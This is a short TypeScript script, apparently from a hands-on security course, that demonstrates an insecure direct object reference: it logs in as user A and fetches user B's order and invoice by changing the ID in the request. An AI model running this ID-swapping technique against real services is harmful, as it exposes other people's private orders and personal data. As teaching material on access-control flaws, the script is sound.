// Day 5 · Break it: log in as user A and open user B's order by changing the ID.
// Usage: npm run attack:day05-idor
import { start } from "./lib";
import { loginAs, request } from "../checks/lib/http";

async function main() {
  start("Day 5 · IDOR: user A reads user B's order");
  const a = await loginAs("userA");
  for (const id of [1, 4]) {
    const reply = await request(`/api/orders/${id}`, { session: a });
    console.log(`GET /api/orders/${id} as user A → ${reply.status}`, reply.status === 200 ? `(belongs to user ${reply.json.userId}, total Rs. ${reply.json.total})` : "");
  }
  const invoice = await request("/api/files/invoice/4", { session: a });
  console.log(`GET /api/files/invoice/4 as user A → ${invoice.status} (${invoice.headers.get("content-type")})`);
  console.log("\nOrder 4 is user B's. Being logged in is not the same as being allowed.");
  process.exit(0);
}

main();
